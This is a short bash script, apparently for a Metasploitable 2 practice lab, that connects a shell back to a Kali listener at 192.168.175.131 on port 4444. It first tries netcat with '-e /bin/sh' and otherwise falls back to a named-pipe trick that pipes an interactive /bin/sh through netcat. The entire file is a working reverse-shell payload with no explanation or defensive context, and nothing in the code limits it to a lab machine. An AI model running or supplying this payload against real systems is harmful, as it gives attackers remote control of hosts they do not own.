#!/bin/bash
# Metasploitable 2: connect a shell back to the Kali listener
A=192.168.175.131
command -v nc >/dev/null || { echo NO_NC; exit 1; }
nc $A 4444 -e /bin/sh 2>/dev/null || { rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc $A 4444 > /tmp/f; }
